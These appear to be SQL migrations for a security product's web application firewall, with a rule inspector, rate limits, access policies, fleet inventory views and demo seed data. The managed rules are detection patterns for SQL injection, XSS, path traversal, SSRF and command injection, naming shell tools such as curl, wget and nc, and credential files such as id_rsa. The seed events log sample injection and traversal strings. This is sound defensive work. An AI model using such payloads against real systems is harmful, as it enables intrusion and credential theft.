 * an application in detect mode, records `would_block` and lets the request
 * through. The more conservative of the two modes always wins.
 */
create or replace function waf_inspect(
  p_app uuid, p_method text, p_uri text,
  p_body text default null, p_headers jsonb default '{}',
  p_ip inet default null, p_principal uuid default null,
  p_identity text default null)
returns table (out_action waf_action, out_rule uuid, out_rule_ref text,
               out_would_block boolean, out_matched_on text,
               out_matched_value text, out_severity text, out_owasp text)
language plpgsql stable as $$
declare
  a waf_application%rowtype;
  r record;
  v_subject text;
  v_hit boolean;
  v_eff waf_mode;
begin
  select * into a from waf_application where id = p_app;
  if not found or a.mode = 'off' then
    return query select 'allow'::waf_action, null::uuid, null::text,
                        false, null::text, null::text, null::text, null::text;
    return;
  end if;

  for r in
    select ru.* from waf_rule ru
     where ru.enabled
       and (ru.tenant_id is null or ru.tenant_id = a.tenant_id)
       and ru.mode <> 'off'
     order by case ru.severity when 'critical' then 0 when 'high' then 1
                               when 'medium' then 2 else 3 end
  loop
    -- an active exception suppresses the rule for this application
    if exists (select 1 from waf_exception e
                where e.rule_id = r.id and e.tenant_id = a.tenant_id
                  and e.expires_on >= current_date
                  and (e.application_id is null or e.application_id = p_app)
                  and (e.path_pattern is null or p_uri ~ e.path_pattern)) then
      continue;
    end if;

    v_subject := case r.target
      when 'uri'    then p_uri
      when 'query'  then split_part(p_uri, '?', 2)
      when 'body'   then coalesce(p_body, '')
      when 'method' then p_method
      when 'header' then coalesce(p_headers::text, '')
      when 'cookie' then coalesce(p_headers->>'cookie', '')
      else coalesce(p_uri, '') || ' ' || coalesce(p_body, '')
    end;

    v_hit := case r.match_kind
      when 'regex'    then v_subject ~* r.pattern
      when 'contains' then position(lower(r.pattern) in lower(v_subject)) > 0
      when 'equals'   then lower(v_subject) = lower(r.pattern)
      else false end;

    if v_hit then
      -- WAF-BR-01: the more conservative mode of the two governs
      v_eff := case when a.mode = 'detect' or r.mode = 'detect'
                    then 'detect'::waf_mode else 'enforce'::waf_mode end;

      return query select
        case when v_eff = 'enforce' then r.action else 'allow'::waf_action end,
        r.id, r.rule_ref,
        (v_eff = 'detect'),
        r.target,
        substring(v_subject from 1 for 200),
        r.severity, r.owasp;
    end if;
  end loop;

  return query select 'allow'::waf_action, null::uuid, null::text,
                      false, null::text, null::text, null::text, null::text;
end $$;

/**
 * Record an inspection and update counters.
 * Separate from waf_inspect so the inspector stays STABLE and testable.
 */
create or replace function waf_record(
  p_app uuid, p_method text, p_uri text, p_action waf_action,
  p_rule uuid, p_rule_ref text, p_would_block boolean,
  p_matched_on text, p_matched_value text, p_severity text, p_owasp text,
  p_ip inet default null, p_principal uuid default null,
  p_identity text default null, p_bot bot_class default 'human',
  p_latency numeric default null)
returns bigint language plpgsql as $$
declare v_tenant uuid; v_id bigint;
begin
  select tenant_id into v_tenant from waf_application where id = p_app;

  insert into waf_event (tenant_id, application_id, rule_id, rule_ref, action,
                         would_block, method, uri, source_ip, principal_id,
                         identity, bot, matched_on, matched_value, severity,
                         owasp, latency_ms)
  values (v_tenant, p_app, p_rule, p_rule_ref, p_action, p_would_block,
          p_method, p_uri, p_ip, p_principal, p_identity, p_bot,
          p_matched_on, p_matched_value, p_severity, p_owasp, p_latency)
  returning id into v_id;

  update waf_application
     set requests_total = requests_total + 1,
         blocked_total = blocked_total + case when p_action = 'block' then 1 else 0 end,
         would_block_total = would_block_total + case when p_would_block then 1 else 0 end,
         latency_p95_ms = coalesce(p_latency, latency_p95_ms)
   where id = p_app;

  if p_rule is not null then
    update waf_rule set matches_total = matches_total + 1 where id = p_rule;
  end if;

  return v_id;
end $$;

/**
 * WAF-BR-03. Rate limiting keyed on identity when we have it.
 * Returns the decision plus the key actually used, so a 429 can explain
 * whether the caller was limited as a person or as an address.
 */
create or replace function waf_rate_check(
  p_limit uuid, p_identity text default null, p_ip inet default null,
  p_api_key text default null, p_now timestamptz default now())
returns table (out_limited boolean, out_subject text, out_key_by text,
               out_hits integer, out_limit integer, out_retry_after integer)
language plpgsql as $$
declare
  l waf_rate_limit%rowtype; v_subject text; v_start timestamptz; v_hits integer;
begin
  select * into l from waf_rate_limit where id = p_limit and enabled;
  if not found then
    return query select false, null::text, null::text, 0, 0, 0; return;
  end if;

  v_subject := case l.key_by
    when 'identity' then coalesce(p_identity, host(p_ip), 'anonymous')
    when 'api_key'  then coalesce(p_api_key, host(p_ip), 'anonymous')
    else coalesce(host(p_ip), 'unknown') end;

  v_start := to_timestamp(floor(extract(epoch from p_now) / l.window_seconds)
                          * l.window_seconds);

  insert into waf_rate_state (tenant_id, limit_id, subject, window_start, hits)
  values (l.tenant_id, p_limit, v_subject, v_start, 1)
  on conflict (limit_id, subject, window_start)
    do update set hits = waf_rate_state.hits + 1
  returning hits into v_hits;

  return query select
    (v_hits > l.requests) and (l.mode = 'enforce'),
    v_subject, l.key_by, v_hits, l.requests,
    greatest(1, l.window_seconds
             - floor(extract(epoch from (p_now - v_start)))::int);
end $$;

/** WAF-AC-03: expiring a patch removes the protection and tells the owner. */
create or replace function waf_expire_patches(p_tenant uuid)
returns table (out_expired integer, out_rules_disabled integer)
language plpgsql as $$
declare v_exp integer := 0; v_dis integer := 0;
begin
  with e as (
    update waf_virtual_patch set expired_at = now()
     where tenant_id = p_tenant and expired_at is null and removed_at is null
       and expires_on < current_date
     returning rule_id)
  select count(*)::int, count(rule_id)::int into v_exp, v_dis from e;

  -- the rule goes with the patch; a patch that outlives its expiry is not a
  -- patch, it is an undocumented permanent control
  update waf_rule set enabled = false
   where id in (select rule_id from waf_virtual_patch
                 where tenant_id = p_tenant and expired_at is not null
                   and rule_id is not null);

  return query select v_exp, v_dis;
end $$;

/** Tuning evidence: which rules fire most, and which are probably wrong. */
create or replace function waf_rule_health(p_tenant uuid, p_days integer default 7)
returns table (rule_id uuid, rule_ref text, name text, severity text,
               mode waf_mode, matches bigint, would_blocks bigint,
               false_positives integer, fp_rate numeric)
language sql stable as $$
  select r.id, r.rule_ref, r.name, r.severity, r.mode,
         count(e.id),
         count(e.id) filter (where e.would_block),
         r.false_positives,
         case when count(e.id) = 0 then null
              else round(100.0 * r.false_positives / count(e.id), 2) end
    from waf_rule r
    left join waf_event e on e.rule_id = r.id
      and e.tenant_id = p_tenant
      and e.occurred_at > now() - (p_days || ' days')::interval
   where r.tenant_id is null or r.tenant_id = p_tenant
   group by r.id, r.rule_ref, r.name, r.severity, r.mode, r.false_positives
   having count(e.id) > 0
   order by count(e.id) desc;
$$;

create or replace view v_waf_event as
select e.*, a.name as application_name, a.hostname,
       r.name as rule_name, r.kind as rule_kind
  from waf_event e
  join waf_application a on a.id = e.application_id
  left join waf_rule r on r.id = e.rule_id;

-- ==========================================================================
-- RLS
-- ==========================================================================
do $$
declare t text;
  tt text[] := array['waf_application','waf_virtual_patch','waf_rate_limit',
                     'waf_rate_state','waf_event','waf_exception'];
begin
  foreach t in array tt loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists tenant_isolation on %I', t);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or tenant_id = current_tenant())
      with check (is_service_role() or tenant_id = current_tenant())$f$, t);
  end loop;
end $$;

-- managed rules are global; custom rules are tenant-owned
alter table waf_rule enable row level security;
drop policy if exists rule_read on waf_rule;
create policy rule_read on waf_rule for select
  using (tenant_id is null or is_service_role() or tenant_id = current_tenant());
drop policy if exists rule_write on waf_rule;
create policy rule_write on waf_rule for all
  using (is_service_role() or tenant_id = current_tenant())
  with check (is_service_role() or tenant_id = current_tenant());

alter table waf_ruleset enable row level security;
drop policy if exists ruleset_read on waf_ruleset;
create policy ruleset_read on waf_ruleset for select using (true);
drop policy if exists ruleset_write on waf_ruleset;
create policy ruleset_write on waf_ruleset for all
  using (is_service_role()) with check (is_service_role());

/**
 * Regex validity check for WAF-E-003. PostgreSQL has no "try compile" so this
 * runs the pattern against a probe string and reports whether it threw.
 * Rejecting at save with the error beats a rule that silently never matches.
 */
create or replace function waf_regex_valid(p_pattern text)
returns boolean language plpgsql immutable as $$
begin
  perform 'probe' ~ p_pattern;
  return true;
exception when others then
  return false;
end $$;

```


## `20260729002500_waf_seed.sql`

```sql
-- ============================================================================
-- CITADEL — 2500 WAF SEED
-- Permissions, the OWASP-aligned managed rule set, and demo wiring.
-- ============================================================================
set search_path = citadel, public;

insert into permission (key, category, description, risk) values
 ('waf.view','waf','View WAF configuration and events','normal'),
 ('waf.rule.write','waf','Create or edit rules','sensitive'),
 ('waf.mode.enforce','waf','Switch a rule set to enforce','critical'),
 ('waf.virtualpatch','waf','Create a virtual patch','sensitive')
on conflict (key) do nothing;

-- ==========================================================================
-- RULE SETS — WAF-FR-01, mapped to the OWASP Top 10 2021
-- ==========================================================================
insert into waf_ruleset (key, name, description, category, owasp) values
 ('owasp-injection','Injection','SQL, NoSQL, command and LDAP injection','injection','A03:2021'),
 ('owasp-xss','Cross-Site Scripting','Reflected, stored and DOM-based XSS','xss','A03:2021'),
 ('owasp-access','Broken Access Control','Path traversal and forced browsing','access','A01:2021'),
 ('owasp-ssrf','Server-Side Request Forgery','Requests coerced to internal targets','ssrf','A10:2021'),
 ('owasp-deser','Insecure Deserialisation','Untrusted object deserialisation','deserialisation','A08:2021'),
 ('owasp-xxe','XML External Entity','Entity expansion and file disclosure','xxe','A05:2021'),
 ('bot-management','Bot Management','Scrapers, scanners and credential stuffing','bot',null)
on conflict (key) do nothing;

-- ==========================================================================
-- MANAGED RULES
--
-- Every one ships in DETECT mode. WAF-BR-01 is not a suggestion: a WAF that
-- arrives enforcing will block something legitimate in its first week and be
-- switched off permanently. Learn first, then promote.
-- ==========================================================================
insert into waf_rule (tenant_id, ruleset_key, rule_ref, kind, name, description,
                      severity, owasp, target, pattern, match_kind, action, mode) values
 -- ── injection
 (null,'owasp-injection','CTDL-942100','managed','SQL injection — union select',
  'Classic UNION-based extraction attempt','critical','A03:2021','any',
  '(?i)union[[:space:]]+(all[[:space:]]+)?select','regex','block','detect'),
 (null,'owasp-injection','CTDL-942110','managed','SQL injection — tautology',
  'Always-true condition used to bypass authentication','critical','A03:2021','any',
  '(?i)(''|%27)[[:space:]]*(or|and)[[:space:]]*(''?[0-9]|''[^'']*''[[:space:]]*=)','regex','block','detect'),
 (null,'owasp-injection','CTDL-942120','managed','SQL injection — comment terminator',
  'Statement truncation with an inline comment','high','A03:2021','any',
  '(?i)(--[[:space:]]|#|/\*).*(from|where|select)','regex','block','detect'),
 (null,'owasp-injection','CTDL-942130','managed','SQL injection — stacked query',
  'Second statement appended after a semicolon','critical','A03:2021','any',
  '(?i);[[:space:]]*(drop|delete|insert|update|truncate)[[:space:]]','regex','block','detect'),
 (null,'owasp-injection','CTDL-932100','managed','Command injection',
  'Shell metacharacters followed by a common binary','critical','A03:2021','any',
  '(?i)[;|`$][[:space:]]*(cat|ls|whoami|curl|wget|nc|bash|sh|powershell)[[:space:]]','regex','block','detect'),
 -- ── xss
 (null,'owasp-xss','CTDL-941100','managed','XSS — script tag',
  'Inline script element in user input','high','A03:2021','any',
  '(?i)<[[:space:]]*script','regex','block','detect'),
 (null,'owasp-xss','CTDL-941110','managed','XSS — javascript URI',
  'javascript: scheme in an attribute','high','A03:2021','any',
  '(?i)javascript[[:space:]]*:','regex','block','detect'),
 (null,'owasp-xss','CTDL-941120','managed','XSS — event handler',
  'Inline event handler attribute','high','A03:2021','any',
  '(?i)on(error|load|click|mouseover|focus)[[:space:]]*=','regex','block','detect'),
 (null,'owasp-xss','CTDL-941130','managed','XSS — svg or iframe payload',
  'Vector elements commonly used to carry script','medium','A03:2021','any',
  '(?i)<[[:space:]]*(svg|iframe|object|embed)','regex','block','detect'),
 -- ── access control
 (null,'owasp-access','CTDL-930100','managed','Path traversal',
  'Relative path escape from the document root','critical','A01:2021','uri',
  '(\.\./|\.\.%2f|%2e%2e/|%2e%2e%2f)','regex','block','detect'),
 (null,'owasp-access','CTDL-930110','managed','Sensitive file access',
  'Direct request for a credential or configuration file','high','A01:2021','uri',
  '(?i)/(\.env|\.git/|web\.config|wp-config\.php|id_rsa|\.aws/credentials)','regex','block','detect'),
 (null,'owasp-access','CTDL-930120','managed','Admin path probing',
  'Unauthenticated probing of administrative endpoints','medium','A01:2021','uri',
  '(?i)/(phpmyadmin|admin\.php|wp-admin|\.well-known/security)','regex','block','detect'),
 -- ── ssrf
 (null,'owasp-ssrf','CTDL-934100','managed','SSRF — cloud metadata',
  'Request coerced toward the instance metadata service','critical','A10:2021','any',
  '(169\.254\.169\.254|metadata\.google\.internal|metadata\.azure\.com)','regex','block','detect'),
 (null,'owasp-ssrf','CTDL-934110','managed','SSRF — loopback target',
  'URL parameter pointing at the host itself','high','A10:2021','query',
  '(?i)(url|uri|target|dest|redirect)=.*(127\.0\.0\.1|localhost|0\.0\.0\.0|\[::1\])','regex','block','detect'),
 -- ── deserialisation and xxe
 (null,'owasp-deser','CTDL-944100','managed','Java deserialisation',
  'Serialised Java object in the request body','critical','A08:2021','body',
  '(rO0AB|aced0005)','regex','block','detect'),
 (null,'owasp-xxe','CTDL-933100','managed','XML external entity',
  'DOCTYPE declaration with an external entity','high','A05:2021','body',
  '(?i)<!(doctype|entity)[^>]*(system|public)','regex','block','detect'),
 -- ── bots
 (null,'bot-management','CTDL-913100','managed','Security scanner',
  'User agent belonging to a known scanning tool','medium',null,'header',
  '(?i)(sqlmap|nikto|nmap|masscan|acunetix|nessus|burp|zaproxy|dirbuster)','regex','block','detect'),
 (null,'bot-management','CTDL-913110','managed','Headless browser',
  'Automation framework signature in the user agent','low',null,'header',
  '(?i)(headlesschrome|phantomjs|puppeteer|playwright|selenium)','regex','challenge','detect')
on conflict (tenant_id, rule_ref) do nothing;

-- ============================================================================
-- DEMO WIRING
-- ============================================================================
do $$
declare
  t_acme uuid; p_ravi uuid; p_priya uuid;
  ar_super uuid; ar_sec uuid; ar_l1 uuid; ar_audit uuid;
  app_portal uuid; app_api uuid;
  r_traversal uuid; vp_rule uuid;
  rl_login uuid;
begin
  select id into t_acme from tenant where slug='acme-india';
  select id into p_ravi  from principal where upn='ravi.menon@acme.co.in';
  select id into p_priya from principal where upn='priya.nair@acme.co.in';
  select id into ar_super from admin_role where tenant_id=t_acme and name='Super Admin';
  select id into ar_sec   from admin_role where tenant_id=t_acme and name='Security Officer';
  select id into ar_l1    from admin_role where tenant_id=t_acme and name='Helpdesk L1';
  select id into ar_audit from admin_role where tenant_id=t_acme and name='Auditor';

  insert into admin_role_permission (role_id, permission_key, effect)
    select ar_super, key, 'allow' from permission where key like 'waf.%'
    on conflict do nothing;

  -- Security Officer may write rules and virtual-patch, but promoting a rule
  -- set to enforce is critical and therefore four-eyes
  insert into admin_role_permission (role_id, permission_key, effect) values
    (ar_sec,'waf.view','allow'),(ar_sec,'waf.rule.write','allow'),
    (ar_sec,'waf.virtualpatch','allow'),(ar_sec,'waf.mode.enforce','deny'),
    (ar_l1,'waf.view','allow'),(ar_audit,'waf.view','allow')
    on conflict do nothing;

  -- one application enforcing, one still learning — the realistic mid-rollout
  -- state, and the one where WAF-BR-01 actually matters
  insert into waf_application (tenant_id, name, hostname, upstream, mode,
                               paranoia_level, latency_p95_ms, created_by)
   values (t_acme,'Customer Portal','portal.acme.co.in','10.20.4.11:8443',
           'enforce', 2, 6.40, p_ravi)
   returning id into app_portal;

  insert into waf_application (tenant_id, name, hostname, upstream, mode,
                               paranoia_level, latency_p95_ms, created_by)
   values (t_acme,'Partner API','api.acme.co.in','10.20.4.21:9000',
           'detect', 1, 4.10, p_ravi)
   returning id into app_api;

  -- promote a subset to enforce; the rest stay in detect while tuning
  update waf_rule set mode = 'enforce'
   where tenant_id is null
     and rule_ref in ('CTDL-942100','CTDL-942110','CTDL-942130','CTDL-930100',
                      'CTDL-934100','CTDL-941100','CTDL-913100');

  select id into r_traversal from waf_rule where rule_ref='CTDL-930100';

  -- WAF-BR-03: identity-keyed, so shared NAT does not punish everyone
  insert into waf_rate_limit (tenant_id, application_id, name, key_by,
                              path_pattern, requests, window_seconds, mode)
   values (t_acme, app_portal, 'Login attempts', 'identity',
           '^/login', 10, 300, 'enforce')
   returning id into rl_login;

  insert into waf_rate_limit (tenant_id, application_id, name, key_by,
                              path_pattern, requests, window_seconds, mode)
   values (t_acme, app_api, 'API burst', 'api_key', null, 1000, 60, 'detect');

  -- a virtual patch for a CVE the application team cannot fix this sprint
  insert into waf_rule (tenant_id, ruleset_key, rule_ref, kind, name, description,
                        severity, target, pattern, match_kind, action, mode, created_by)
   values (t_acme, null, 'VP-2026-21385', 'virtual_patch',
     'Virtual patch — CVE-2026-21385 LSASS report endpoint',
     'Blocks the vulnerable parameter shape until the upstream fix ships',
     'critical', 'query', '(?i)report_tpl=.*\.\./', 'regex', 'block', 'enforce', p_ravi)
   returning id into vp_rule;

  insert into waf_virtual_patch (tenant_id, application_id, rule_id, cve_id,
                                 description, expires_on, fix_reference,
                                 owner_id, created_by)
   values (t_acme, app_portal, vp_rule, 'CVE-2026-21385',
     'Path traversal in the report template parameter',
     current_date + 21, 'JIRA APP-4471 — fix scheduled for the 2026.8 release',
     p_ravi, p_ravi);

  -- one expiring within the week, so the sweep and the warning have something
  insert into waf_virtual_patch (tenant_id, application_id, cve_id, description,
                                 expires_on, fix_reference, owner_id, created_by)
   values (t_acme, app_api, null,
     'Temporary block on the legacy /v0 upload path',
     current_date + 4, 'JIRA APP-4402 — endpoint removal in progress',
     p_priya, p_ravi);

  -- events: a genuine block, a would-block from the detect-mode app, and a
  -- reported false positive, so the tuning view has real material
  perform waf_record(app_portal,'GET','/search?q=1%27%20UNION%20SELECT%20password%20FROM%20users',
    'block',(select id from waf_rule where rule_ref='CTDL-942100'),'CTDL-942100',
    false,'any','1'' UNION SELECT password FROM users','critical','A03:2021',
    '89.64.12.7'::inet,null,null,'malicious_bot',5.8);

  perform waf_record(app_portal,'GET','/files?path=../../etc/passwd',
    'block', r_traversal,'CTDL-930100',
    false,'uri','../../etc/passwd','critical','A01:2021',
    '89.64.12.7'::inet,null,null,'malicious_bot',4.2);

  perform waf_record(app_api,'POST','/v1/import',
    'allow',(select id from waf_rule where rule_ref='CTDL-941100'),'CTDL-941100',
    true,'body','<script>legacy template</script>','high','A03:2021',
    '10.20.4.90'::inet,p_priya,'priya.nair@acme.co.in','human',3.1);

  perform waf_record(app_portal,'GET','/health',
    'allow',null,null,false,null,null,null,null,
    '10.20.4.5'::inet,null,null,'good_bot',1.2);

  -- the would-block above is a false positive: legacy content, not an attack
  update waf_rule set false_positives = 1 where rule_ref = 'CTDL-941100';

  insert into waf_exception (tenant_id, rule_id, application_id, path_pattern,
                             reason, owner_id, expires_on)
   values (t_acme,(select id from waf_rule where rule_ref='CTDL-941100'),
     app_api,'^/v1/import',
     'Legacy import payloads contain template markup; migration tracked in APP-4455',
     p_priya, current_date + 60);
end $$;

```


## `20260729002600_fleet.sql`

```sql
-- ===========================================================================
-- Agent Fleet — the inventory of every machine running the CITADEL agent.
--
-- WHY THIS EXISTS
--
-- The product could enrol an agent and then lose it. `POST /v1/agent/enroll`
-- inserted into `host` and returned 201. Nothing created the matching
-- `endpoint_state` row. Every inventory read in the product goes through
-- `v_endpoint_posture`, which INNER JOINs `endpoint_state` — so a freshly
-- installed agent was invisible in the console, invisible to
-- `GET /v1/endpoints`, and absent from the posture summary the dashboard
-- counts.
--
-- Reproduced before writing this migration:
--     enroll NEW-LAPTOP-07  → 201 Created
--     host rows             → 6
--     v_endpoint_posture    → 5
--     /v1/endpoints         → 5   (NEW-LAPTOP-07 missing)
--
-- That is the worst shape a defect can take in an inventory system. It does
-- not error. The operator sees a clean list of five healthy machines and has
-- no way to know a sixth exists. Coverage gaps are precisely what an endpoint
-- console is for, so the one machine that most needs attention — the one whose
-- agent has not yet reported protection state — is the one it hides.
--
-- Three changes:
--   1. A trigger so enrolment ALWAYS produces protection state.
--   2. Backfill for any host already orphaned.
--   3. `v_agent_fleet` — LEFT JOINed, so the fleet view can never lose a host
--      again, whatever else goes wrong downstream.
-- ===========================================================================

set search_path = citadel, public;

-- ── 1. enrolment always creates protection state ──────────────────────────
--
-- Defaults to 'unknown', not 'protected'. A machine that has not told us what
-- it is running is unknown, and the console shows it as such. Claiming
-- protection we cannot evidence would be worse than admitting ignorance.

create or replace function ensure_endpoint_state()
returns trigger language plpgsql as $$
declare
  v_policy uuid;
begin
  -- The tenant default policy, if one exists; null is acceptable.
  -- protection_policy.os_family is os_family[], not a scalar — a policy
  -- declares which platforms it covers. Membership, not equality.
  select pp.id into v_policy
    from protection_policy pp
   where pp.tenant_id = new.tenant_id
     and pp.is_default
     and pp.enabled
     and (pp.os_family is null or new.os_family = any (pp.os_family))
   limit 1;

  insert into endpoint_state (host_id, tenant_id, policy_id, state)
  values (new.id, new.tenant_id, v_policy, 'unknown')
  on conflict (host_id) do nothing;

  return new;
end;
$$;

drop trigger if exists trg_host_endpoint_state on host;
create trigger trg_host_endpoint_state
  after insert on host
  for each row execute function ensure_endpoint_state();

-- ── 2. backfill anything already orphaned ─────────────────────────────────

insert into endpoint_state (host_id, tenant_id, policy_id, state)
select h.id, h.tenant_id,
       (select pp.id from protection_policy pp
         where pp.tenant_id = h.tenant_id and pp.is_default and pp.enabled
           and (pp.os_family is null or h.os_family = any (pp.os_family))
         limit 1),
       'unknown'
  from host h
  left join endpoint_state e on e.host_id = h.id
 where e.host_id is null
on conflict (host_id) do nothing;

-- ── 3. the fleet view ─────────────────────────────────────────────────────
--
-- LEFT JOIN on purpose. v_endpoint_posture is the *protection* view and its
-- inner join is defensible there; this is the *inventory* view, and an
-- inventory that can drop rows is not an inventory.
--
-- `connectivity` is derived from heartbeat age rather than the stored
-- `host.state`, because a machine that was healthy when it last spoke and has
-- since gone silent is not healthy — it is unreachable, and those need
-- different responses.

create or replace view v_agent_fleet as
select
  h.id                        as host_id,
  h.tenant_id,
  h.hostname,
  h.fqdn,
  h.os_family,
  h.os_version,
  h.kernel,
  h.arch,
  h.distro,
  h.agent_version,
  h.capabilities,
  hp.name                     as pool,
  h.state                     as host_state,
  h.health_score,
  h.enrolled_at,
  h.last_heartbeat,

  -- connectivity, derived from the heartbeat rather than trusted from a column
  case
    when h.last_heartbeat is null then 'never_reported'
    when h.last_heartbeat > now() - interval '15 minutes' then 'online'
    when h.last_heartbeat > now() - interval '24 hours'   then 'stale'
    else 'offline'
  end                         as connectivity,

  case when h.last_heartbeat is null then null
       else round(extract(epoch from (now() - h.last_heartbeat)) / 60.0)::bigint
  end                         as minutes_since_heartbeat,

  -- protection posture, null-safe because the row may be brand new
  coalesce(e.state, 'unknown')::protection_state as protection_state,
  coalesce(e.realtime_active,    false) as realtime_active,
  coalesce(e.behavioral_active,  false) as behavioral_active,
  coalesce(e.ml_active,          false) as ml_active,
  coalesce(e.selfprotect_active, false) as selfprotect_active,
  coalesce(e.isolated,           false) as isolated,
  e.signature_version,
  e.model_version,
  e.engine_version,
  coalesce(e.detections_7d,    0) as detections_7d,
  coalesce(e.quarantine_count, 0) as quarantine_count,
  coalesce(e.tamper_attempts,  0) as tamper_attempts,
  e.last_scan_at,
  p.name                          as policy_name,

  -- Has this agent ever actually reported anything, or did it only enrol?
  (e.host_id is not null and e.state <> 'unknown') as has_reported,

  -- One honest verdict per machine, in the order an operator triages.
  case
    when h.last_heartbeat is null                          then 'never_reported'
    when h.last_heartbeat < now() - interval '24 hours'    then 'unreachable'
    when coalesce(e.isolated, false)                       then 'isolated'
    when coalesce(e.state,'unknown') = 'at_risk'           then 'at_risk'
    when coalesce(e.state,'unknown') = 'unknown'           then 'awaiting_report'
    when coalesce(e.state,'unknown') = 'disabled'          then 'disabled'
    when h.last_heartbeat < now() - interval '15 minutes'  then 'stale'
    when coalesce(e.state,'unknown') = 'degraded'          then 'degraded'
    else 'healthy'
  end                         as fleet_status

from host h
left join endpoint_state    e  on e.host_id = h.id
left join host_pool         hp on hp.id     = h.pool_id
left join protection_policy p  on p.id      = e.policy_id;

-- ── fleet summary, for the KPI strip ──────────────────────────────────────

create or replace function agent_fleet_summary(p_tenant uuid)
returns table (
  total              bigint,
  online             bigint,
  stale              bigint,
  offline            bigint,
  never_reported     bigint,
  awaiting_report    bigint,
  at_risk            bigint,
  isolated           bigint,
  windows            bigint,
  linux              bigint,
  macos              bigint,
  agent_versions     bigint,
  oldest_agent       text
)
language sql stable as $$
  select
    count(*),
    count(*) filter (where connectivity = 'online'),
    count(*) filter (where connectivity = 'stale'),
    count(*) filter (where connectivity = 'offline'),
    count(*) filter (where connectivity = 'never_reported'),
    count(*) filter (where fleet_status = 'awaiting_report'),
    count(*) filter (where protection_state = 'at_risk'),
    count(*) filter (where isolated),
    count(*) filter (where os_family = 'windows'),
    count(*) filter (where os_family = 'linux'),
    count(*) filter (where os_family = 'macos'),
    count(distinct agent_version),
    min(agent_version)
  from v_agent_fleet
  where tenant_id = p_tenant;
$$;

-- ── permissions ───────────────────────────────────────────────────────────
-- Read is bundled with endpoint.view: anyone who may see endpoint posture may
-- see which machines exist. Retiring a host is separate and destructive.

insert into permission (key, category, description, risk) values
  ('fleet.view',   'endpoint', 'View the agent fleet inventory',     'normal'),
  ('fleet.retire', 'endpoint', 'Retire a host and revoke its agent', 'critical')
on conflict (key) do nothing;

-- grant fleet.view everywhere endpoint.view is already granted, so the screen
-- is usable by the roles that should already have it
insert into admin_role_permission (role_id, permission_key)
select rp.role_id, 'fleet.view'
  from admin_role_permission rp
 where rp.permission_key = 'endpoint.view'
on conflict do nothing;

insert into admin_role_permission (role_id, permission_key)
select rp.role_id, 'fleet.retire'
  from admin_role_permission rp
 where rp.permission_key = 'endpoint.isolate'
on conflict do nothing;


-- ── seed: make the demo fleet tell a coherent story ───────────────────────
--
-- The core seed set state='healthy' and health_score=96 but never set
-- last_heartbeat, so every seeded host was 'never_reported' in the fleet view
-- — a machine simultaneously described as healthy and as having never spoken.
-- The fleet view is right and the seed was wrong: connectivity is derived from
-- the heartbeat, so the heartbeat has to exist.
--
-- Deliberately not uniform. A fleet where everything is green teaches an
-- evaluator nothing, and the states worth seeing are the awkward ones.

-- `last_heartbeat is null` guards every one of these. On a real deployment a
-- host called SRV-APP-01 may well exist and be reporting; re-running a
-- migration must never rewrite a live machine's heartbeat backwards. These
-- only ever touch a row that has never reported, which is exactly the seeded
-- demo estate and never a production host.

update host set last_heartbeat = now() - interval '2 minutes'
 where hostname in ('SRV-APP-01','SRV-APP-02','LNX-CAD-01')
   and last_heartbeat is null;

-- on an older agent and drifting: recently seen, but overdue
update host set last_heartbeat = now() - interval '40 minutes'
 where hostname = 'MAC-BUILD-01'
   and last_heartbeat is null;

-- the one that needs attention: degraded, old agent, silent for two days
update host set last_heartbeat = now() - interval '2 days'
 where hostname = 'SRV-APP-03'
   and last_heartbeat is null;

```


